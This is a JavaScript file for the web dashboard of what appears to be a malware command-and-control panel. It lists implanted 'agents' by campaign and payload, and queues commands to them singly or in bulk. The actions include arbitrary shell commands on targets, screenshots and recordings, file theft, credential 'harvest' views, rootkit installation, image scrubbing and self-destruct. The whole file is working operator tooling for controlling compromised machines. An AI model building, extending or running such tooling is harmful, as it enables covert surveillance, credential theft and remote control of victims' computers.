/* ============================================================
   Fleet UI — dynamic command registry forms, history, bulk ops
   ============================================================ */

(function () {
    let commandSpecs = null;
    const commandResults = {};
    let agentCommands = [];
    let fleetAgents = [];

    function esc(str) {
        if (str === null || str === undefined) return '';
        const div = document.createElement('div');
        div.textContent = String(str);
        return div.innerHTML;
    }

    function el(id) { return document.getElementById(id); }

    function relative(ts) {
        if (!ts) return '--';
        return formatRelativeTime(ts);
    }

    async function getSpecs(force = false) {
        if (commandSpecs && !force) return commandSpecs;
        const data = await apiFetch('/api/dashboard/fleet/commands/available');
        commandSpecs = (data && data.commands) || [];
        return commandSpecs;
    }

    const COMMAND_GROUPS = [
        { name: 'Recon', actions: ['ping', 'get_status', 'shell', 'list_dir', 'sleep'] },
        { name: 'Capture', actions: ['screenshot', 'capture_start', 'capture_stop', 'recording_start', 'recording_stop'] },
        { name: 'Files', actions: ['file_upload', 'file_download'] },
        { name: 'Harvest', actions: ['harvest'] },
        { name: 'Lifecycle', actions: ['shutdown', 'restart', 'self_destruct'] },
        { name: 'Stealth', actions: ['apply_profile', 'update_config', 'set_adaptive', 'set_budget', 'scrub_images', 'rootkit_install', 'rootkit_uninstall'] },
    ];

    function actionOption(spec) {
        return `<option value="${esc(spec.action)}">${esc(spec.action)}${spec.destructive ? ' ⚠' : ''} — ${esc(spec.description || '')}</option>`;
    }

    function fillActionSelect(select, specs, includePlaceholder = true) {
        if (!select) return;
        const current = select.value;
        const byAction = Object.fromEntries(specs.map(s => [s.action, s]));
        const used = new Set();
        let html = includePlaceholder ? '<option value="">Select action...</option>' : '';
        for (const group of COMMAND_GROUPS) {
            const groupSpecs = group.actions.map(a => byAction[a]).filter(Boolean);
            if (!groupSpecs.length) continue;
            groupSpecs.forEach(s => used.add(s.action));
            html += `<optgroup label="${esc(group.name)}">${groupSpecs.map(actionOption).join('')}</optgroup>`;
        }
        const other = specs.filter(s => !used.has(s.action));
        if (other.length) {
            html += `<optgroup label="Other">${other.map(actionOption).join('')}</optgroup>`;
        }
        select.innerHTML = html;
        if (current && specs.some(s => s.action === current)) select.value = current;
    }

    async function runQuickAction(action) {
        let agentIds = [];
        if (el('agentDetailsPage')) {
            agentId = el('agentDetailsPage').dataset.agentId || '';
            if (agentId) agentIds = [agentId];
        } else {
            agentIds = Array.from(document.querySelectorAll('.agent-row-check:checked')).map(cb => cb.value);
        }
        if (!agentIds.length) {
            showToast('Select at least one agent', '', 'warning');
            return;
        }
        let parameters = {};
        if (action === 'shell') {
            const command = prompt('Shell command to run on target:');
            if (!command) return;
            parameters = { command };
        } else if (action === 'self_destruct') {
            if (!confirm(`Self-destruct ${agentIds.length} agent(s)? This wipes their data and uninstalls them.`)) return;
        }
        try {
            const res = await apiSend('/api/dashboard/fleet/commands/bulk', 'POST', {
                agent_ids: agentIds,
                action,
                parameters,
                priority: action === 'self_destruct' ? 'HIGH' : 'NORMAL',
            });
            showToast('Quick action queued', `${(res.queued || []).length} queued, ${(res.skipped || []).length} skipped`, 'success');
            if (el('agentDetailsPage')) loadCommands().catch(() => {});
        } catch (e) {
            showToast('Quick action failed', e.message || '', 'error');
        }
    }

    function renderParamFields(container, spec) {
        if (!container) return;
        container.innerHTML = '';
        if (!spec || !spec.params || !Object.keys(spec.params).length) {
            container.innerHTML = '<div class="form-hint">No parameters required.</div>';
            return;
        }
        for (const [name, schema] of Object.entries(spec.params)) {
            const type = schema.type || 'str';
            const required = !!schema.required;
            const field = document.createElement('div');
            field.className = 'param-field';
            if (type === 'bool') {
                const label = document.createElement('label');
                label.className = 'check-row';
                label.innerHTML = `<input type="checkbox" data-param="${esc(name)}" data-type="bool" ${schema.default ? 'checked' : ''}> ${esc(name)}${required ? ' *' : ''}`;
                field.appendChild(label);
            } else {
                const label = document.createElement('label');
                label.className = 'form-label';
                label.textContent = `${name}${required ? ' *' : ''}`;
                field.appendChild(label);
                let input;
                if (type === 'dict' || type === 'list') {
                    input = document.createElement('textarea');
                    input.className = 'form-textarea';
                    input.rows = 2;
                    input.placeholder = schema.default !== undefined ? JSON.stringify(schema.default) : (type === 'dict' ? '{}' : '[]');
                } else if (type === 'int' || type === 'float') {
                    input = document.createElement('input');
                    input.type = 'number';
                    input.className = 'form-input';
                    if (type === 'float') input.step = 'any';
                    if (schema.default !== undefined) input.value = schema.default;
                } else {
                    input = document.createElement('input');
                    input.type = 'text';
                    input.className = 'form-input';
                    if (schema.default !== undefined) input.value = schema.default;
                }
                input.dataset.param = name;
                input.dataset.type = type;
                input.dataset.required = required ? '1' : '0';
                field.appendChild(input);
            }
            if (schema.description) {
                const hint = document.createElement('div');
                hint.className = 'form-hint';
                hint.textContent = schema.description;
                field.appendChild(hint);
            }
            container.appendChild(field);
        }
    }

    function collectParamValues(container) {
        const out = {};
        if (!container) return out;
        for (const input of container.querySelectorAll('[data-param]')) {
            const name = input.dataset.param;
            const type = input.dataset.type;
            const required = input.dataset.required === '1';
            if (type === 'bool') {
                out[name] = !!input.checked;
                continue;
            }
            const raw = (input.value !== undefined ? String(input.value) : '').trim();
            if (raw === '') {
                if (required) throw new Error(`Parameter '${name}' is required`);
                continue;
            }
            if (type === 'int') {
                const n = Number(raw);
                if (!Number.isFinite(n)) throw new Error(`Parameter '${name}' must be a number`);
                out[name] = Math.trunc(n);
            } else if (type === 'float') {
                const n = Number(raw);
                if (!Number.isFinite(n)) throw new Error(`Parameter '${name}' must be a number`);
                out[name] = n;
            } else if (type === 'dict' || type === 'list') {
                try {
                    out[name] = JSON.parse(raw);
                } catch {
                    throw new Error(`Parameter '${name}' must be valid JSON`);
                }
            } else {
                out[name] = raw;
            }
        }
        return out;
    }

    function rawJsonText(container) {
        if (!container) return '';
        return container.textContent || '';
    }

    function formatResult(action, result, cmdId = '') {
        if (result === null || result === undefined) return '<span class="text-muted">No result</span>';
        let summary = '';
        if (typeof result === 'object' && result.error) {
            summary += `<div class="badge badge-red" style="margin-bottom:6px">${esc(result.error)}</div>`;
        }
        if (action === 'shell') {
            if (result.stdout) summary += `<pre class="result-stdout">${esc(result.stdout)}</pre>`;
            if (result.stderr) summary += `<pre class="result-stdout" style="margin-top:4px;border-color:rgba(245,166,35,.3)">${esc(result.stderr)}</pre>`;
            summary += `<div style="display:flex;gap:6px;margin-top:5px;flex-wrap:wrap">
                <span class="badge">rc=${esc(result.returncode)}</span>
                ${result.truncated ? '<span class="badge badge-amber">truncated</span>' : ''}
            </div>`;
        } else if (action === 'file_upload') {
            summary += `<div class="result-summary">
                <div style="font-weight:600">${esc(result.name || 'file')}</div>
                <div class="artifact-meta">${esc(result.size || 0)} bytes · sha256 ${esc(String(result.sha256 || '').slice(0, 16))}${result.truncated ? ' · TRUNCATED' : ''}</div>
                ${result.truncated ? '<span class="badge badge-amber">truncated</span>' : ''}
                ${result.content_b64 ? `<button class="btn btn-sm" onclick="FleetUI.downloadResult('${esc(cmdId)}')">Download ${esc(result.name || 'file')}</button>` : ''}
            </div>`;
        } else if (action === 'screenshot') {
            if (result.content_b64) {
                summary += `<img src="data:image/jpeg;base64,${esc(result.content_b64)}" alt="Screenshot" style="max-width:100%;max-height:200px;border-radius:8px;border:1px solid var(--border);margin-bottom:6px">`;
            }
            summary += `<div class="artifact-meta">${esc(result.size || 0)} bytes${result.truncated ? ' · truncated' : ''}</div>`;
        } else if (action === 'list_dir') {
            const entries = result.entries || [];
            summary += `<div class="artifact-meta">${entries.length} entries${result.truncated ? ' (truncated)' : ''}</div>
                <div style="font-size:11.5px;color:var(--text-secondary);margin-top:4px">${entries.slice(0, 12).map(e => `${e.type === 'dir' ? '📁' : '📄'} ${esc(e.name)}`).join('  ·  ')}${entries.length > 12 ? ' …' : ''}</div>`;
        } else if (action === 'harvest') {
            const items = result.items || [];
            summary += `<div class="badge badge-amber">${items.length} item${items.length === 1 ? '' : 's'}</div>
                <div class="artifact-meta" style="margin-top:4px">${items.slice(0, 3).map(i => esc(i.identifier || i.username || i.url || i.key_type || 'item')).join(', ')}${items.length > 3 ? ' …' : ''}</div>`;
        } else if (action === 'file_download') {
            summary += `<div class="result-summary"><div>${esc(result.path || '')}</div><div class="artifact-meta">${esc(result.size || 0)} bytes</div></div>`;
        } else if (action === 'self_destruct' || action === 'shutdown' || action === 'restart') {
            summary += `<span class="badge badge-red">${esc(result.status || action)}</span>`;
        } else {
            const keys = Object.keys(result).slice(0, 6);
            summary += `<div class="artifact-meta">${keys.map(k => `${esc(k)}=${esc(typeof result[k] === 'object' ? JSON.stringify(result[k]) : result[k])}`).join(' · ')}</div>`;
        }
        const raw = JSON.stringify(result, null, 2);
        summary += `<details class="result-details"><summary>Raw JSON</summary><pre class="result-stdout">${esc(raw)}</pre></details>`;
        return summary;
    }

    function downloadResult(cmdId) {
        const result = commandResults[cmdId];
        if (!result || !result.content_b64) {
            showToast('File content unavailable', '', 'warning');
            return;
        }
        const binary = atob(result.content_b64);
        const bytes = new Uint8Array(binary.length);
        for (let i = 0; i < binary.length; i++) bytes[i] = binary.charCodeAt(i);
        const blob = new Blob([bytes]);
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = result.name || 'download.bin';
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        URL.revokeObjectURL(url);
    }

    // ------------------------------------------------------------------
    // Fleet index (bulk actions, select, filters)
    // ------------------------------------------------------------------

    async function initFleetIndex() {
        const specs = await getSpecs();
        const bulkAction = el('bulkAction');
        fillActionSelect(bulkAction, specs, true);
        bulkAction.addEventListener('change', () => {
            const spec = specs.find(s => s.action === bulkAction.value);
            el('bulkParamWrap').style.display = spec ? 'block' : 'none';
            renderParamFields(el('bulkFields'), spec);
            const rawToggle = el('bulkRawToggle');
            if (rawToggle && spec && spec.destructive) rawToggle.checked = false;
        });
        el('bulkRawToggle').addEventListener('change', () => {
            const raw = el('bulkRawToggle').checked;
            el('bulkFields').style.display = raw ? 'none' : 'block';
            el('bulkRawTextarea').style.display = raw ? 'block' : 'none';
        });
        el('fleetSearch').addEventListener('input', renderFleetTable);
        el('fleetCampaignFilter').addEventListener('change', renderFleetTable);
        el('refreshFleetBtn').addEventListener('click', () => loadFleet().catch(console.error));
        el('bulkSendBtn').addEventListener('click', () => sendBulk().catch(console.error));
        el('selectAllAgents').addEventListener('change', (e) => {
            document.querySelectorAll('.agent-row-check').forEach(cb => { cb.checked = e.target.checked; });
            updateBulkCount();
        });
        document.querySelectorAll('.quick-action-btn').forEach(btn => {
            btn.addEventListener('click', () => runQuickAction(btn.dataset.action));
        });
        await loadFleet();
        setInterval(() => {
            if (!document.hidden) loadFleet().catch(() => {});
        }, 10000);
    }

    async function loadFleet() {
        const data = await apiFetch('/api/dashboard/fleet/agents');
        fleetAgents = (data && data.agents) || [];
        renderFleetSummary();
        renderFleetTable();
        populateCampaignFilter();
    }

    function renderFleetSummary() {
        const online = fleetAgents.filter(a => String(a.status || '').toUpperCase() === 'ONLINE').length;
        const campaigns = new Set();
        fleetAgents.forEach(a => {
            if (a.campaign) campaigns.add(a.campaign);
            (a.tags || []).forEach(t => { if (String(t).startsWith('campaign:')) campaigns.add(String(t).split(':')[1]); });
        });
        const set = (id, v) => { const e = el(id); if (e) e.textContent = v; };
        set('fleetTotal', fleetAgents.length);
        set('fleetOnline', online);
        set('fleetOffline', Math.max(0, fleetAgents.length - online));
        set('fleetCampaigns', campaigns.size);
    }

    function populateCampaignFilter() {
        const select = el('fleetCampaignFilter');
        if (!select) return;
        const current = select.value;
        const campaigns = new Set();
        fleetAgents.forEach(a => {
            if (a.campaign) campaigns.add(a.campaign);
            (a.tags || []).forEach(t => { if (String(t).startsWith('campaign:')) campaigns.add(String(t).split(':')[1]); });
        });
        select.innerHTML = '<option value="">All Campaigns</option>' + Array.from(campaigns).sort().map(c =>
            `<option value="${esc(c)}">${esc(c)}</option>`
        ).join('');
        if (current) select.value = current;
    }

    function renderFleetTable() {
        const tbody = el('fleetBody');
        if (!tbody) return;
        const search = (el('fleetSearch').value || '').toLowerCase().trim();
        const campaignFilter = el('fleetCampaignFilter').value;
        const filtered = fleetAgents.filter(agent => {
            const tags = agent.tags || [];
            const campaign = agent.campaign || (tags.find(t => String(t).startsWith('campaign:')) || '').split(':')[1] || '';
            if (campaignFilter && campaign !== campaignFilter) return false;
            if (search) {
                const hay = `${agent.hostname || ''} ${agent.agent_id || ''} ${agent.platform || ''} ${tags.join(' ')} ${campaign}`.toLowerCase();
                if (!hay.includes(search)) return false;
            }
            return true;
        });
        if (!filtered.length) {
            tbody.innerHTML = '<tr><td colspan="7" class="empty-state-sm">No agents match this filter</td></tr>';
            updateBulkCount();
            return;
        }
        tbody.innerHTML = filtered.map(agent => {
            const status = String(agent.status || 'OFFLINE').toUpperCase();
            const badge = status === 'ONLINE' ? 'badge-green' : (status === 'BUSY' ? 'badge-amber' : 'badge-red');
            const tags = agent.tags || [];
            const tagHtml = tags.length
                ? tags.slice(0, 5).map(t => `<span class="tag-chip">${esc(t)}</span>`).join('') + (tags.length > 5 ? `<span class="tag-chip">+${tags.length - 5}</span>` : '')
                : '<span class="text-muted">—</span>';
            return `
                <tr data-agent-id="${esc(agent.agent_id)}">
                    <td class="checkbox-cell"><input type="checkbox" class="agent-row-check" value="${esc(agent.agent_id)}" onchange="FleetUI.updateBulkCount()"></td>
                    <td>
                        <a href="/fleet/agents/${encodeURIComponent(agent.agent_id)}" style="font-weight:600;color:var(--text-primary)">${esc(agent.hostname || agent.agent_id)}</a>
                        <div class="artifact-meta">${esc(String(agent.agent_id).slice(0, 18))}</div>
                    </td>
                    <td><span class="badge ${badge}">${esc(status)}</span></td>
                    <td>${esc(agent.platform || '--')} <span class="text-muted small">${esc(agent.version || '')}</span></td>
                    <td>${tagHtml}</td>
                    <td style="font-family:var(--font-mono);font-size:11px">${relative(agent.last_seen)}</td>
                    <td style="text-align:right;white-space:nowrap">
                        <a class="btn btn-sm" href="/fleet/agents/${encodeURIComponent(agent.agent_id)}">Details</a>
                        <a class="btn btn-sm" href="/agents/${encodeURIComponent(agent.agent_id)}">Timeline</a>
                    </td>
                </tr>`;
        }).join('');
        updateBulkCount();
    }

    function updateBulkCount() {
        const checked = document.querySelectorAll('.agent-row-check:checked');
        const bar = el('bulkBar');
        const count = el('bulkSelectedCount');
        if (count) count.textContent = String(checked.length);
        if (bar) bar.style.display = checked.length ? 'flex' : 'none';
    }

    async function sendBulk() {
        const checked = Array.from(document.querySelectorAll('.agent-row-check:checked')).map(cb => cb.value);
        if (!checked.length) {
            showToast('Select at least one agent', '', 'warning');
            return;
        }
        const action = el('bulkAction').value;
        if (!action) {
            showToast('Choose an action', '', 'warning');
            return;
        }
        const specs = await getSpecs();
        const spec = specs.find(s => s.action === action);
        if (spec && spec.destructive && !confirm(`Run destructive action '${action}' on ${checked.length} agent(s)?`)) return;
        let parameters = {};
        try {
            if (el('bulkRawToggle').checked) {
                const raw = (el('bulkRawTextarea').value || '').trim();
                parameters = raw ? JSON.parse(raw) : {};
            } else {
                parameters = collectParamValues(el('bulkFields'));
            }
        } catch (e) {
            showToast('Invalid parameters', e.message || '', 'error');
            return;
        }
        const priority = el('bulkPriority').value || 'NORMAL';
        try {
            const res = await apiSend('/api/dashboard/fleet/commands/bulk', 'POST', {
                agent_ids: checked,
                action,
                parameters,
                priority,
            });
            showToast('Bulk command queued', `${(res.queued || []).length} queued, ${(res.skipped || []).length} skipped`, 'success');
            document.querySelectorAll('.agent-row-check').forEach(cb => { cb.checked = false; });
            highlightRows(res.queued || []);
            updateBulkCount();
        } catch (e) {
            showToast('Bulk command failed', e.message || '', 'error');
        }
    }

    function highlightRows(ids) {
        ids.forEach(id => {
            const row = document.querySelector(`tr[data-agent-id="${CSS.escape(id)}"]`);
            if (row) { row.style.background = 'rgba(255,36,66,0.12)'; setTimeout(() => row.style.background = '', 1600); }
        });
    }

    // ------------------------------------------------------------------
    // Agent details (command form, history, harvest, files, system)
    // ------------------------------------------------------------------

    let agentId = '';

    async function initAgentDetails() {
        agentId = el('agentDetailsPage').dataset.agentId || '';
        wireTabs();
        const specs = await getSpecs();
        const select = el('cmd-action');
        fillActionSelect(select, specs, false);
        select.addEventListener('change', onActionChange);
        el('rawJsonToggle').addEventListener('change', onRawToggle);
        el('sendCommandBtn').addEventListener('click', () => sendSingleCommand().catch(console.error));
        el('refreshCommandsBtn').addEventListener('click', () => loadCommands().catch(console.error));
        el('saveTagsBtn').addEventListener('click', () => saveTags().catch(console.error));
        document.querySelectorAll('.quick-action-btn').forEach(btn => {
            btn.addEventListener('click', () => runQuickAction(btn.dataset.action));
        });
        onActionChange();
        await loadAgent();
        await Promise.all([loadCommands(), loadHarvest(), loadFiles()]);
        setInterval(() => {
            if (!document.hidden && el('tab-commands').classList.contains('active')) loadCommands().catch(() => {});
        }, 5000);
    }

    function wireTabs() {
        document.querySelectorAll('[data-tab]').forEach(btn => {
            btn.addEventListener('click', () => {
                document.querySelectorAll('[data-tab]').forEach(b => b.classList.remove('active'));
                document.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
                btn.classList.add('active');
                const panel = el(btn.dataset.tab);
                if (panel) panel.classList.add('active');
                if (btn.dataset.tab === 'tab-harvest') loadHarvest().catch(console.error);
                if (btn.dataset.tab === 'tab-files') loadFiles().catch(console.error);
                if (btn.dataset.tab === 'tab-system') loadAgent().catch(console.error);
            });
        });
    }

    async function onActionChange() {
        const specs = await getSpecs();
        const spec = specs.find(s => s.action === el('cmd-action').value);
        renderParamFields(el('cmdFields'), spec);
        el('cmdFields').style.display = el('rawJsonToggle').checked ? 'none' : 'block';
        el('cmd-params').style.display = el('rawJsonToggle').checked ? 'block' : 'none';
        const hint = el('cmdActionHint');
        if (hint) hint.textContent = spec ? spec.description : '';
    }

    function onRawToggle() {
        const raw = el('rawJsonToggle').checked;
        el('cmdFields').style.display = raw ? 'none' : 'block';
        el('cmd-params').style.display = raw ? 'block' : 'none';
    }

    async function sendSingleCommand() {
        const action = el('cmd-action').value;
        if (!action) {
            showToast('Choose an action', '', 'warning');
            return;
        }
        const specs = await getSpecs();
        const spec = specs.find(s => s.action === action);
        if (spec && spec.destructive && !confirm(`Run destructive action '${action}' on this agent?`)) return;
        let params = {};
        try {
            if (el('rawJsonToggle').checked) {
                const raw = (el('cmd-params').value || '').trim();
                params = raw ? JSON.parse(raw) : {};
            } else {
                params = collectParamValues(el('cmdFields'));
            }
        } catch (e) {
            showToast('Invalid parameters', e.message || '', 'error');
            return;
        }
        const priority = el('cmd-priority').value || 'NORMAL';
        try {
            await apiSend(`/api/dashboard/fleet/agents/${encodeURIComponent(agentId)}/command`, 'POST', {
                action,
                parameters: params,
                priority,
            });
            showToast('Command queued', action, 'success');
            setTimeout(() => loadCommands().catch(() => {}), 1000);
        } catch (e) {
            showToast('Command failed', e.message || '', 'error');
        }
    }

    async function loadAgent() {
        const agent = await apiFetch(`/api/dashboard/fleet/agents/${encodeURIComponent(agentId)}`);
        const info = el('agentInfo');
        const system = el('agentSystemInfo');
        const headerTitle = el('agentHeaderTitle');
        if (!agent) {
            if (info) info.innerHTML = '<div class="empty-state-sm">Agent not found or fleet unavailable</div>';
            return;
        }
        if (headerTitle) headerTitle.textContent = agent.hostname || agent.agent_id;
        const status = String(agent.status || 'OFFLINE').toUpperCase();
        const badge = status === 'ONLINE' ? 'badge-green' : (status === 'BUSY' ? 'badge-amber' : 'badge-red');
        const tags = agent.tags || [];
        const infoHtml = `
            <div style="display:flex;align-items:center;gap:8px;margin-bottom:10px">
                <span class="badge ${badge}">${esc(status)}</span>
                ${agent.campaign ? `<span class="tag-chip">campaign:${esc(agent.campaign)}</span>` : ''}
                ${agent.payload_id ? `<span class="tag-chip">payload:${esc(agent.payload_id)}</span>` : ''}
            </div>
            <div class="agent-meta-grid">
                <div class="agent-meta-item"><div class="label">Agent ID</div><div class="value" style="font-family:var(--font-mono);font-size:11px">${esc(agent.agent_id)}</div></div>
                <div class="agent-meta-item"><div class="label">Platform</div><div class="value">${esc(agent.platform || '--')}</div></div>
                <div class="agent-meta-item"><div class="label">Version</div><div class="value">${esc(agent.version || '--')}</div></div>
                <div class="agent-meta-item"><div class="label">IP Address</div><div class="value" style="font-family:var(--font-mono);font-size:11px">${esc(agent.ip_address || '--')}</div></div>
                <div class="agent-meta-item"><div class="label">Last Seen</div><div class="value">${relative(agent.last_seen)}</div></div>
                <div class="agent-meta-item"><div class="label">Capabilities</div><div class="value">${Object.entries(agent.capabilities || {}).filter(([, v]) => v).map(([k]) => k).join(', ') || '—'}</div></div>
            </div>`;
        if (info) info.innerHTML = infoHtml;

        const tagsInput = el('agentTagsInput');
        if (tagsInput && document.activeElement !== tagsInput) tagsInput.value = tags.join(', ');

        if (system) {
            const caps = Object.entries(agent.capabilities || {}).map(([k, v]) =>
                `<div class="client-row"><span class="setting-key">${esc(k)}</span><span class="setting-value ${v ? 'bool-true' : 'bool-false'}">${v ? 'enabled' : 'disabled'}</span></div>`
            ).join('');
            system.innerHTML = `
                <div class="client-row"><span class="setting-key">Status</span><span class="setting-value">${esc(status)}</span></div>
                <div class="client-row"><span class="setting-key">Tags</span><span class="setting-value" style="font-size:11px">${tags.map(t => `<span class="tag-chip">${esc(t)}</span>`).join('') || '—'}</span></div>
                <div style="margin-top:12px">${caps || '<div class="empty-state-sm">No capabilities reported</div>'}</div>`;
        }
    }

    async function loadCommands() {
        const data = await apiFetch(`/api/dashboard/fleet/agents/${encodeURIComponent(agentId)}/commands`);
        agentCommands = (data && data.commands) || [];
        const tbody = el('commandsBody');
        if (!tbody) return;
        if (!agentCommands.length) {
            tbody.innerHTML = '<tr><td colspan="4" class="empty-state-sm">No commands sent yet</td></tr>';
            return;
        }
        tbody.innerHTML = agentCommands.map(cmd => {
            const id = cmd.command_id || '';
            if (cmd.result !== undefined && cmd.result !== null) commandResults[id] = cmd.result;
            const status = String(cmd.status || 'PENDING').toUpperCase();
            const badge = status === 'COMPLETED' ? 'badge-green' : status === 'FAILED' ? 'badge-red' : status === 'PENDING' ? 'badge-amber' : 'badge-blue';
            const ts = cmd.timestamp ? new Date(cmd.timestamp * 1000).toLocaleString() : '--';
            const resultHtml = status === 'COMPLETED'
                ? formatResult(cmd.action, cmd.result, id)
                : (cmd.error_message ? `<span class="text-danger">${esc(cmd.error_message)}</span>` : '<span class="text-muted">—</span>');
            return `
                <tr>
                    <td><span class="badge">${esc(cmd.action)}</span><div class="artifact-meta">${esc(String(id).slice(0, 8))}</div></td>
                    <td><span class="badge ${badge}">${esc(status)}</span></td>
                    <td style="font-family:var(--font-mono);font-size:11px">${esc(ts)}</td>
                    <td style="white-space:normal;max-width:520px">${resultHtml}</td>
                </tr>`;
        }).join('');
    }

    async function saveTags() {
        const raw = (el('agentTagsInput').value || '').split(',').map(s => s.trim()).filter(Boolean);
        try {
            const res = await apiSend(`/api/dashboard/fleet/agents/${encodeURIComponent(agentId)}/tags`, 'POST', { tags: raw });
            showToast('Tags updated', `${(res.tags || []).length} tags`, 'success');
            await loadAgent();
        } catch (e) {
            showToast('Tag update failed', e.message || '', 'error');
        }
    }

    async function loadHarvest() {
        const container = el('agentHarvestList');
        if (!container) return;
        const data = await apiFetch(`/api/dashboard/fleet/agents/${encodeURIComponent(agentId)}/harvest`);
        const items = (data && data.items) || [];
        if (!items.length) {
            container.innerHTML = '<div class="empty-state-sm">No harvest items for this agent yet</div>';
            return;
        }
        container.innerHTML = items.map(item => {
            const d = item.data || {};
            const label = d.identifier || d.username || d.url || d.host || d.name || d.browser || 'item';
            return `<div class="harvest-card">
                <div class="harvest-card-head">
                    <div><span class="badge badge-red">${esc(item.harvest_type || 'item')}</span> <span style="font-weight:600">${esc(label)}</span></div>
                    <span class="feed-time">${relative(item.created_at)}</span>
                </div>
                <pre class="harvest-value">${esc(JSON.stringify(d, null, 2))}</pre>
            </div>`;
        }).join('');
    }

    async function loadFiles() {
        const tbody = el('agentFilesBody');
        if (!tbody) return;
        const data = await apiFetch(`/api/dashboard/fleet/agents/${encodeURIComponent(agentId)}/files`);
        const files = (data && data.files) || [];
        if (!files.length) {
            tbody.innerHTML = '<tr><td colspan="5" class="empty-state-sm">No file transfers yet</td></tr>';
            return;
        }
        tbody.innerHTML = files.map(f => `
            <tr>
                <td><span class="badge">${esc(f.action)}</span></td>
                <td>${esc(f.name || f.path || '—')}</td>
                <td>${esc(f.size || 0)} bytes</td>
                <td><span class="badge ${f.status === 'COMPLETED' ? 'badge-green' : 'badge-amber'}">${esc(f.status)}</span></td>
                <td style="font-family:var(--font-mono);font-size:11px">${relative(f.timestamp)}</td>
            </tr>`).join('');
    }

    window.FleetUI = {
        getSpecs,
        renderParamFields,
        collectParamValues,
        formatResult,
        downloadResult,
        updateBulkCount,
    };

    document.addEventListener('DOMContentLoaded', () => {
        if (document.getElementById('fleetIndexPage')) {
            initFleetIndex().catch(console.error);
        }
        if (document.getElementById('agentDetailsPage')) {
            initAgentDetails().catch(console.error);
        }
    });
})();
